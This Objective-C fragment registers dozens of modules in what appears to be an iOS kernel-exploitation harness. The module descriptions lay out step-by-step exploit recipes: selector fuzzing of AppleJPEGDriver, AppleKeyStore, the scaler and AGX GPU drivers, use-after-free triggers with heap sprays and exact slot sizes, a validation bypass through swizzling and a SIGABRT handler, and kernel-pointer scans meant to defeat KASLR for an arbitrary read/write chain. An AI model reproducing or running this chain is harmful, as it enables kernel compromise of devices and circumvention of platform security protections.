    [self.modules addObject:@{@"name":@"MobileGestalt cache poison", @"desc":@"SystemGroup write -> plist read process-wide", @"status":@"PIVOT", @"block":[^{ return RunRootPath(@"MobileGestalt cache poison") ?: RunModule(@"MobileGestalt cache poison"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"writetosymlinked", @"desc":@"PUBLIC: write anywhere under /var/mobile/Containers (fixed 26.2b2)", @"status":@"PUBLIC", @"block":[^{ return RunRootPath(@"writetosymlinked") ?: RunModule(@"writetosymlinked"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Unified: JSC R/W + dyld oracle", @"desc":@"both primitives in ONE process (JSContext + dlopen) -> NativeExecutable->m_function", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"Unified: JSC R/W + dyld oracle"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"dyld PAC oracle -> signPointer", @"desc":@"CVE-2026-20700: signPointer/context control -> signed gadgets", @"status":@"PROVEN", @"block":[^{ return RunRootPath(@"dyld PAC oracle") ?: RunModule(@"dyld PAC oracle"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver selectors", @"desc":@"CVE-2026-20687: user client OPEN = surface present (no fire)", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"AppleJPEGDriver") ?: RunModule(@"AppleJPEGDriver"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"openable selector sweep", @"desc":@"the three user clients the sandbox CAN open (AppleJPEGDriver, AppleM2ScalerCSCDriver, AppleKeyStore) - sweeps selectors 0..255 with no payload and 0..63 with a 4-scalar payload, and reports every non-refused return code. The existing probes only open and close, so the vulnerable selectors have never been driven.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"openable sweep") ?: RunModule(@"openable sweep"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"keystore drive", @"desc":@"AppleKeyStore is the only one of the three openable user clients that actually accepts calls (sel 0/1/16 -> kr=0). This varies the inputs to those three selectors - eleven scalar patterns, then STRUCTURED struct input (a distinct value in every 8-byte field, not one constant) at 8..1024 bytes - and captures the returned struct contents, since the previous run's output was all zeros and told us nothing.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"keystore drive") ?: RunModule(@"keystore drive"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"scaler userclient types", @"desc":@"AppleM2ScalerCSCDriver answers 0xe00002c7 (kIOReturnNotPermitted) on nearly every selector at type 0 - a permission gate, not an absent ABI. The user-client TYPE selects which selector set the driver exposes, so this opens at types 0..7 and re-sweeps 0..63 looking for one that is not gated.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"scaler types") ?: RunModule(@"scaler types"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"scaler drive (sel 11)", @"desc":@"the type sweep found sel=11 is the ONE AppleM2ScalerCSCDriver selector that returns KERN_SUCCESS on every userclient type (the other 55 are NotPermitted), and the module note says the shared scheduler at +0x1fe4 is the public write site. This drives sel=11 with twelve scalar patterns then STRUCTURED struct input at 8..1024 bytes, capturing every return code and the output bytes.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"scaler drive") ?: RunModule(@"scaler drive"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"scaler layout hunt", @"desc":@"sel=11 takes a struct (scalars get 0xe00002c2) and a 1024-byte struct produced a 664-byte capability reply, so the driver parses our input. The classic way a struct-taking kext selector becomes a write is an embedded length/count not validated against the buffer it came in - so this puts a large length in the leading word while the real buffer stays 64 bytes, and a count x elementsize pair, and watches for a fault or a reply that changes size.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"scaler layout") ?: RunModule(@"scaler layout"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"size descriptor mismatch", @"desc":@"the permission gate (0xe00002c7) sits in front of the write selectors so they cannot be called directly, but IOConnectCallStructMethod takes the size from US: if the declared size is larger than the buffer we actually own, the kernel copies `size` bytes out of our heap, and if the driver then treats any of those bytes as a pointer, an offset or a length, we get a kernel write aimed from userspace. Declares 64..1 MiB against real buffers of 8..64 bytes on both openable clients.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"size mismatch") ?: RunModule(@"size mismatch"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOKit plane enumeration", @"desc":@"the surface probe matched by NAME (IOServiceNameMatching matches only the IOName property), so a driver registered under any other name is invisible to it. This walks the whole IOService plane and tries IOServiceOpen on every service at user-client types 0..3, so nothing is missed - it is the complete map of what the sandbox can reach.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"plane enum") ?: RunModule(@"plane enum"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"real surface drive", @"desc":@"the plane walk found IOCoreSurfaceRoot (type 0) and AGXAcceleratorG15P_B0 (type 1) openable - the REAL names. The existing modules looked up IOSurfaceRoot and IOGPUFamily, neither of which exists as a service name, so they were driving nothing. This opens the real services, sweeps selectors 0..255, then struct input at 8..256 bytes on the first 32 selectors.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"real surface") ?: RunModule(@"real surface"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"surface iocore (IOCoreSurfaceRoot)", @"desc":@"the combined real-surface module hung silently: three services, a 256-selector sweep and a 32x6 struct sweep each, and zero output - so the hang could not be localised. This drives ONE service, IOCoreSurfaceRoot at type 0 (the real IOSurfaceRoot name), and announces every call BEFORE making it, so the log ends on the exact call that hangs. Scalars 0..31 then struct 8..256 B on 0..15.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"surface iocore") ?: RunModule(@"surface iocore"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"surface agx (AGXAcceleratorG15P_B0)", @"desc":@"the GPU accelerator is openable at user-client type 1 - that is the IOGPUFamily surface with a known kernel bug (CVE-2026-64788) in the module table. Same per-call logging as surface iocore so a hang is localised to the exact selector instead of killing the whole sweep.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"surface agx") ?: RunModule(@"surface agx"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"surface ane (ANEDriverRoot)", @"desc":@"the Apple Neural Engine root user client is openable at type 1. Same per-call logging so a hang is localised to the exact selector.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"surface ane") ?: RunModule(@"surface ane"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"ANE drive (sel 1)", @"desc":@"the type sweep found the ONE ungated selector on the Neural Engine root user client: sel=1 returns KERN_SUCCESS at type 1 AND at type 4, while the other 31 selectors are refused. That is a real reachable selector - the first found anywhere that is neither a no-op (AppleKeyStore 0/1/16) nor a fixed capability query (AppleM2ScalerCSCDriver 11). It answered with no input at all, so this varies the input - eleven scalar patterns, then structured struct input at 8..1024 bytes - and captures every reply, plus the selectors around it in case 0 and 2 are reachable too.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"ane drive") ?: RunModule(@"ane drive"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"write hunt (all clients, 4096 B)", @"desc":@"hunts a kernel write across every openable client at once. Two live leads: ANE sel=1 returns kr=0 only with NO input and its OUTPUT has never been read, and AGX sel=8 is the only selector anywhere whose return code depends on the input size (0xe00002c2 below 128 bytes, 0xe00002be at 128/256). This reads ANE sel=1's output with a zero-length input, then feeds a 4096-byte structured buffer into selectors 0..63 of all six openable clients and reports every selector that is not simply refused - a write site is a selector that stays reachable when given a large controlled buffer.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"write hunt") ?: RunModule(@"write hunt"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"size threshold (where refusal becomes a hang)", @"desc":@"localised the first real kernel-side bug: IOConnectCallStructMethod(ANEDriverRoot type=1, sel=0, 4096 B in, 4096 B out) HANGS, while the same selector answers instantly with 0xe00002c2 when given scalars or a small struct. A hang on a large struct is the classic signature of a length that is trusted and then used to walk or copy, so this walks the struct size from 8 bytes to 4096 and finds the exact byte count where the instant refusal turns into the hang. AGX sel=8 is swept the same way, since it is the other selector whose return code already depends on the input size.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"size threshold") ?: RunModule(@"size threshold"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"field probe (which fields are read)", @"desc":@"the 4096-byte struct hunt rewrote the surface: AppleKeyStore, previously recorded as no-ops, has ~20 selectors that parse a struct and return distinct status codes (0xe00002c1 on sel 5/6/20-22/33/34/36-39/41/51/53/63, 0xe00002e2 on 8/19/32, 0xe00002f0 on 17/35, 0xe00002e6 on 54), and AppleJPEGDriver sel=4 answers a 4096-byte struct with kIOReturnError. A status that moves when a field moves proves the driver read that field, and a status that reaches kr=0 means a real operation was found. This varies the leading words of the struct one at a time across eighteen patterns and reports every code change.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"field probe") ?: RunModule(@"field probe"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JPEG geometry hunt (width x height)", @"desc":@"the field probe showed the leading 8-byte words move no status code, but AppleJPEGDriver sel=4 is the one selector that accepts a 4096-byte struct and answers kIOReturnError, and the module note names startDecoder/timeout as the vulnerable path (CVE-2026-20687). A JPEG decoder's parameters are WIDTH and HEIGHT as 32-bit values, and the classic kernel bug is an unchecked width*height (or width*height*bytes_per_pixel) that overflows and drives a heap copy. Puts candidate width/height pairs in the first two 32-bit slots - chosen so pairs overflow - and sweeps 400 combinations, then the input size itself, watching for a fault or a code that stops being bad-argument.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg geometry") ?: RunModule(@"jpeg geometry"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore OOB probe (real ABI)", @"desc":@"uses the actual struct layout from the public CVE-2026-65343 PoC, which explains why every earlier probe of this driver returned a fixed code: we were feeding a 4096-byte filler buffer into fields the driver parses as a header. The real layout is 28 bytes - [0..15] ACMHandle, [16..19] cmd_type, [20..23] cmd_size, [24..27] declared_length - and declared_length is the OOB field. Three phases: declared_length=0x800 across selectors 1..163, then a declared_length sweep on the 24 selectors already known to be live, then a cmd_type sweep. READ only - it cannot panic the device. The close() UAF PoC is deliberately NOT implemented because it kernel-panics.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"aks oob") ?: RunModule(@"aks oob"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore handle capture", @"desc":@"arms a DYLD_INTERPOSE hook on IOConnectCallMethod and drives Security.framework operations, capturing the (connection, 16-byte ACM handle) of a genuine in-process AppleKeyStore call. The interpose writes into __DATA,__interpose in our own binary, which dyld processes at image-load time before the kernel marks __DATA_CONST read-only - so it works where fishhook does not, and it is pass-through unless armed so it cannot break anything else. A sideloaded app has no Secure Enclave entitlement, so this reports honestly which operation, if any, reached the driver.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"aks handle capture") ?: RunModule(@"aks handle capture"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore OOB replay (captured handle)", @"desc":@"replays the OOB probe with the ACM handle captured by the interpose, across declared_length 0x100..0x1000 and selectors 1..163. Without a valid handle the driver can reject the call before _LibSer_SEPControl_Deserialize runs, which would make the probe report nothing for the wrong reason.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"aks captured") ?: RunModule(@"aks captured"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver decode ABI", @"desc":@"validates the decode ABI that the public CVE-2026-20687 PoC documents, which explains our earlier dead end: sel=4 takes structIn=0x1000 (which is what we were probing) but the DECODER is sel=1 with an 88-byte struct. Tests every selector with the struct size its dispatch-table entry declares, then a real sync decode, an async decode with a non-zero asyncToken, and sel=6 with its 0xDA0 struct. A synchronous decode returning kr=0 on real surfaces is the gate for everything that follows.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg abi") ?: RunModule(@"jpeg abi"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF (CVE-2026-20687)", @"desc":@"drives the use-after-free that the decode ABI just proved reachable on this device. An async decode (sel=1, asyncToken != 0) returns kr=0 here, and queue_io_gated leaves (req+0x78) in the per-codec vector at driver self+192; closing the connection frees the JpegRequest without dequeuing it, so a later HW completion walks the stale queue and reads *(node+8). On the A14 there is no MTE, so that read succeeds instead of faulting. Phase 1 is 100 sequential victim-close-reclaim cycles, phase 2 is a concurrent race plus an OOL mach_msg spray of exactly 0x440 bytes. Everything is written to Documents/jpeguaf.log as it happens, because a kernel panic kills the streamed stdout but not the file.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf") ?: RunModule(@"jpeg uaf"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver sync-decode probe", @"desc":@"finds the sync decode that times out, which is the missing trigger. The UAF run completed without a panic (500 victim, 900 reclaim, driver healthy 4/4, wired delta 0), so the stale queue was never walked - and the public PoC's panic is deferred to Camera, whose SYNC decode waits 10s and then times out, and it is that timeout path that frees the request without dequeuing it. Our sync decode returns 0xe00002c2 while the same struct with asyncToken != 0 returns kr=0, so the sync path validates something extra. Isolates it: token 0 vs non-zero, then inSize, outSize, subsampling, flags, codecID, offsets and overflowing dimensions one at a time, each call timed.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg sync") ?: RunModule(@"jpeg sync"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver stall hunt", @"desc":@"finds the decode that never completes, which is the missing trigger for the UAF. The sync probe proved sel=1 with asyncToken=0 answers kr=0 in 0 ms for almost every field combination, so a working sync decode is in hand - but the UAF needs one that TIMES OUT, because the timeout path is the only place pool_free() runs without dequeuing (req+0x78). Tries a garbage source, JPEGs truncated at 50/25/10/2 percent while declaring the full size, a destination surface too small for the output, and eight threads of concurrent sync decodes to saturate the codec pool. Every call is timed, so a stall shows up as ~10 s instead of 0 ms.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg stall") ?: RunModule(@"jpeg stall"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF round 2 (stall-triggered)", @"desc":@"drives the UAF with the stall that was actually measured. Eight threads of concurrent sync decodes on one connection gave max=120015 ms with ok=0 and 11 errors out of 32, so concurrent sync decodes saturate the codec pool and the requests sit in the per-codec vector - exactly the state the bug needs. Queues sync decodes that hang, closes the connection under them so the requests are freed while their nodes stay queued, reclaims the freed 0x440 slots with fresh async requests, then forces HW activity to walk the stale queue. Five rounds, each logged to Documents/jpeguaf.log because a panic kills the streamed stdout but not the file.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf2") ?: RunModule(@"jpeg uaf2"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF round 3 (codec-breaker first)", @"desc":@"tests the order dependency that stopped round 2. Round 2 got all 32 concurrent sync decodes back (returned=32 errs=0) where the stall hunt had hung for 120 s, and the only difference was that the stall hunt ran the garbage and truncated-JPEG probes FIRST - those answer 0xe00002d1, and a decode that is accepted but cannot complete is what leaves a codec with a dangling setup pointer. Runs the same concurrent burst twice, once on a clean driver and once after four garbage decodes, and reports the timing of each so the dependency is measured rather than assumed, then closes under the queued requests, reclaims and forces HW activity.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf3") ?: RunModule(@"jpeg uaf3"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF round 4 (real JPEG burst)", @"desc":@"tests the one combination round 3 left out. Round 3 disproved the codec-breaker hypothesis as it was built - both the clean and broken-codec variants answered identically (errs=32, max=3-5 ms) - but its burst used the GARBAGE source, which the driver rejects instantly with 0xe00002d1, so nothing ever queued behind anything. The stall hunt's 120 s hang used the REAL 2048x2048 JPEG. So: break a codec with garbage decodes on a separate connection, then fire the concurrent burst at the REAL JPEG source so the requests queue behind a codec that cannot finish them. Both variants reported, then close under the queued requests, reclaim and force HW activity.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf4") ?: RunModule(@"jpeg uaf4"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF round 5 (one connection)", @"desc":@"tests the last remaining difference from the stall hunt. Rounds 3 and 4 both came back clean (ok=32, max 34-57 ms) while the stall hunt hung for 120 s, and the only shape difference left is the CONNECTION: the stall hunt opened one connection at the start of the module, ran the garbage and truncated probes on it, and fired the concurrent burst on that same handle. Rounds 3 and 4 split the breaker and the burst across separate connections. So: garbage decodes and the concurrent real-JPEG burst on one and the same connection, then close it under the queued requests, reclaim and force HW activity.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf5") ?: RunModule(@"jpeg uaf5"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Scaler scheduler UAF (CVE-2026-43655)", @"desc":@"the one remaining lead with an actual kernel write in it, and affected on this device (fixed in iOS 26.5, this is 26.2 beta 1). The driver keeps scheduler state shared across all scaler clients; closing a connection frees its operation storage but not the shared scheduler heap, so a later scheduler pass reads AND writes through stale pointers into memory reallocated to other connections - offsets +0xc1c and +0x1fe4 are writes. Follows the disclosed recipe: baseline sync op, victim marker 0xDEAD0001 via selector 10, 50 async ops, close, then 50 spray connections marked 0xBEEF0002, then drive scheduler cycles. Expected to panic; everything is logged to Documents/jpeguaf.log as it happens.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"scaler uaf") ?: RunModule(@"scaler uaf"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Scaler operation probe", @"desc":@"closes the measurement gap in the scheduler UAF. The UAF ran without a panic but its operation helper ignored the return code and the selector-1 struct layout was guessed, so whether any operation was actually queued is not known - a gap in the measurement rather than a result. Reports the return code of selector 1 with the layout that was used, then varies the surface IDs, dimensions and token, reports selector 10's marker calls, and sweeps 0..23 with the struct to count how many selectors accept it at all.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"scaler op") ?: RunModule(@"scaler op"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JPEG camera prime (hold for Camera)", @"desc":@"primes the driver and HOLDS the state for the Camera trigger. The public PoC's panic is deferred: the app primes with async decodes and closes its connections, then Camera performs its own sync decode which waits 10 s, times out, and frees a request WITHOUT dequeuing its queue node - and a later HW completion walks the stale queue and reads *(node+8). On the A14 there is no MTE so that read succeeds instead of faulting. An app cannot open Camera itself, so this primes and then holds for about two minutes, logging a marker so the operator knows when to open Camera. Everything is written to Documents/jpeguaf.log, because a panic kills the streamed stdout but not the file.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"camera prime") ?: RunModule(@"camera prime"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"JpegRequest UAF round 6 (stall replay)", @"desc":@"drops the Camera route entirely - it is blocked by a Location Services modal that survives every relaunch (verified by screenshot), so the viewfinder never starts and no sync decode happens. Instead this replays the stall hunt's exact preamble on ONE connection (real decodes at 64/512/1024/2048, a garbage source, four truncated JPEGs declaring the full size, a too-small destination), then fires the concurrent burst on that same connection, waits 15 s for the requests to sit in the driver's timeout, closes the connection under them, reclaims the freed 0x440 slots and forces HW activity. A sync decode stuck in the driver's 10 s wait IS the timeout path - the only place pool_free() runs without dequeuing (req+0x78).", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg uaf6") ?: RunModule(@"jpeg uaf6"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOConnectTrap2 probe", @"desc":@"maps an IOKit entry point that has never been tested. Every probe so far used IOConnectCallMethod/IOConnectCallStructMethod, but the public CVE-2026-64788 PoC reaches the GPU resource path through IOConnectTrap2 - a different entry point with a different argument convention that takes (connect, selector, arg0, arg1) as raw scalars with no struct marshalling. A driver that validates nothing there gets a direct 64-bit argument from us. Sweeps 0..63 on all seven openable clients, then sel=3 with real arguments in case 0,0 is what gets refused.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap probe") ?: RunModule(@"trap probe"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOCoreSurfaceRoot trap2 argument hunt", @"desc":@"drills the one surface where IOConnectTrap2 actually discriminates. The trap probe found IOCoreSurfaceRoot answers sel=6 and sel=7 with 0xe00002bf and everything else kr=0, while AppleJPEGDriver, AppleKeyStore, AppleM2ScalerCSCDriver, ANEDriverRoot and AppleCLCD2 answer kr=0 for all 64 selectors - which looks like the trap path being ignored rather than worked. IOCoreSurfaceRoot is the IOSurface service, the family with a known UAF, and IOConnectTrap2 hands the driver two raw 64-bit scalars with no struct marshalling at all, so a selector that reads them gets a fully controlled value. Sweeps selectors 0..255 with nine argument pairs and reports every code that is neither kr=0 nor the known 0xe00002bf.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"surface trap") ?: RunModule(@"surface trap"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOGPUFamily UAF (CVE-2026-64788)", @"desc":@"runs the one public PoC documented as working on this exact hardware - iPhone 12 / A14, affected on iOS 26.2 (fixed 26.6.1). create_resource_iosurface allocates an IOGPUSysMemory in kalloc.256, registers it, then an ADDS width+height overflow check returns kIOReturnInvalid without releasing it, leaving a stale live table entry. Triggered via Metal newTextureWithDescriptor:iosurface:plane: with a 1x65535 IOSurface, and detected with IOConnectTrap2(conn,3,id,0): every ID answers 0xe00002c2 before, the stale one answers 0xe0002be after. The PoC's DYLD_INTERPOSE validation bypass is replaced because interposing is dead on this build (measured: the hook saw zero of our own calls) - the bypass here is ObjC swizzling of the descriptor validator, a no-op NSAssertionHandler, and a SIGABRT handler that siglongjmps out of abort(). Expected to panic; everything is logged to Documents/jpeguaf.log.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"gpu uaf") ?: RunModule(@"gpu uaf"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"GPU resource connection finder", @"desc":@"finds the real GPU resource connection. The first GPU UAF run found conn=0x5a03 but that is almost certainly wrong - the port scan accepts the first port whose trap2(p,3,1,0) is not one of three excluded codes, and on this build trap2 returns kr=0 for nearly everything, so it picked an arbitrary port. The proof is the baseline: the PoC expects every ID 1..128 to answer 0xe00002c2 and instead all 128 answered something else. Measures the actual distribution of trap2 sel=3 codes across every mach send right in the task, and probes the AGXAcceleratorG15P_B0 user clients we can open directly at every type - a connection we know is real.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"gpu conn") ?: RunModule(@"gpu conn"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGXAccelerator trap2 probe", @"desc":@"probes the GPU resource connection that we can open ourselves. The mach-port scan finds exactly one port whose trap2(sel=3,id=1) is not 0xe00002c2, but that port answers kr=0 for every id, so it is a no-op port and not the resource connection. The plane enumeration proved AGXAcceleratorG15P_B0 opens at type 1, so this walks the IOService plane to find it (not by name, which is what openUserClient does and what may be failing), opens it at types 0..7, and probes trap2 sel=3 across IDs 1..32 plus the whole selector range.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx trap") ?: RunModule(@"agx trap"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Systematic selector fuzz", @"desc":@"fuzzes the surface we can actually reach, now that it is mapped correctly. The plane walk - not IOServiceNameMatching - is what finds the services: it found 66 openable of 1210, including AGXAcceleratorG13P_B0 which the name-based lookup missed entirely. Walks the plane, opens every service at types 0..3, and for each connection sweeps selectors 0..63 through BOTH entry points: IOConnectTrap2 with 21 controlled scalar arguments (small ints, length-like values and marker patterns - deliberately no wild kernel pointers, because a fuzz run that panics teaches nothing), and IOConnectCallStructMethod with a distinct value in every 8-byte word of a 256-byte struct so a driver that reads any one of them sees something new. Reports every return code that is not one of the four boring ones. A code that changes when the argument changes is a field the driver read; a fault is a bug. Everything is logged to Documents/jpeguaf.log as it happens.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"selector fuzz") ?: RunModule(@"selector fuzz"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGXAcceleratorG13P_B0 selector 4 drill", @"desc":@"drills the one argument-dependent selector the fuzzer found on the whole surface. IOConnectTrap2(AGXAcceleratorG13P_B0, type=1, sel=4, arg) returns kr=0xe for args 2,3,4,7,8,0x10 and one of the boring codes for the rest - the driver READS the argument we hand it, which nothing else on the surface does, and 0xe is not a standard IOKit code so it is a driver-specific status. IOConnectTrap2 gives two raw 64-bit scalars with no marshalling, so if this selector takes an offset, a length or an index it is the shortest path to a kernel write found so far. Maps arg to code across the whole range for selector 4 and its neighbours, and sweeps the second argument independently to see whether the two are independent.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx sel4") ?: RunModule(@"agx sel4"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX selector 4 boundary hunt", @"desc":@"locates the exact limit of the argument-validated selector the fuzzer and the drill found. trap2(AGX G13P, type=1, sel=4, arg0=2, arg1=X) accepts X=0 with kr=0, rejects X=1, accepts X in [2,0x100] with kr=0xe and rejects X>=0x1ff - so the driver validates arg1 against a limit in (0x100,0x1ff). A bounded index like that is where an off-by-one or a missing check on a neighbouring path lives. Binary-searches the boundary to the exact value, maps which arg0 values arm the check (arg0=0 made it a no-op returning kr=0 for everything), finds the same boundary on selectors 5 and 6, walks the boundary on selectors 3..8, and tries the struct form of sel=4 to see whether it also returns readable data.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx boundary") ?: RunModule(@"agx boundary"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX off-by-one probe (index 256)", @"desc":@"drills the off-by-one the boundary hunt found. The limit is exactly 256 and 256 ITSELF is accepted - sel=4/5/6 answer 0xe for 255 and 256 and 0xe00002c2 for 257 - so the driver's check is arg1 <= 256 while a 256-entry table would have valid indices 0..255, making index 256 one past the end. The struct form also writes output whose non-zero byte count depends on the argument. Compares 255/256/257 on selectors 3..8 with timing, dumps the struct-form output across the accepted range, checks whether touching index 256 changes any other selector's behaviour, and hammers index 256 two thousand times looking for a leak or a fault.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx offbyone") ?: RunModule(@"agx offbyone"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Full kernel-pointer scan", @"desc":@"scans the whole address space for a kernel pointer, which is the one thing the chain is blocked on - the proven arbitrary read/write has nothing to aim at and KASLR cannot be defeated. The earlier scan reported zero but looked for one narrow pattern. Walks every mapped region of the task with mach_vm_region and scans each for any 8-byte value in any kernel range: 0xfffffff0xxxxxxxx (kernel heap), 0xfffffe00xxxxxxxx (kernel text on arm64e), 0xffffff80xxxxxxxx (the classic arm64 kernel base) and 0xffffffffxxxxxxxx. A single hit gives the KASLR slide and turns the arbitrary read/write into a kernel-capable primitive.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kptr scan") ?: RunModule(@"kptr scan"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Kernel-pointer table dump", @"desc":@"dumps and identifies the kernel-pointer table the full scan found. That scan found 78305 kernel-range values in our own address space, and among them a run of pointers 0x100 apart - 0xfffffff007044000, 0xfffffff007044100, 0xfffffff007044200, 0xfffffff007044400, 0xfffffff007044800 - which is a table of kernel objects, one per 256-byte entry, and 256 is exactly the index limit the AGX G13P type=1 selector 4 accepts. A table of kernel pointers in userspace is the KASLR leak the chain has been missing. Finds the longest 0x100-spaced run, dumps the whole table, and reports it against the known static kernel base for this build.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kptr table") ?: RunModule(@"kptr table"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Kernel-pointer verification", @"desc":@"decides whether the kernel-range values are real. The first scan reported 78305, but that number is mostly an artefact of the filter - 0xffffffffffffffff is just -1, one of the most common values in memory, and it matched. The dump also showed the five 0x100-spaced values sitting in the same buffer as our own test canaries (0xaabbccddeeff0011, 0x1122334455667788, CANARY), which suggests our own data rather than a kernel table. Re-scans accepting only values that could actually be kernel heap pointers - high word exactly 0xfffffff0, low word in the kernel heap range, not a sentinel - and dumps the bytes before the first hit so the owning structure is visible, plus the region it lives in.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kptr verify") ?: RunModule(@"kptr verify"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Kernel-pointer source hunt", @"desc":@"finds which call puts the kernel pointers in our memory. Ten strict kernel-heap pointers are confirmed, byte-stable across runs, and the same value appears in five different buffers - but which operation fills them is not known, and that matters, because a buffer the kernel fills on demand is a reproducible leak and a structure we can groom. Scans strictly, then performs one candidate operation at a time and re-scans after each: creating an IOSurface, opening the AGX user client, creating a Metal device, issuing an IOCoreSurfaceRoot trap2 sweep, and allocating a plain control buffer so the delta from ordinary allocation is visible too.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kptr source") ?: RunModule(@"kptr source"); } copy], @"auto":@(NO)}];
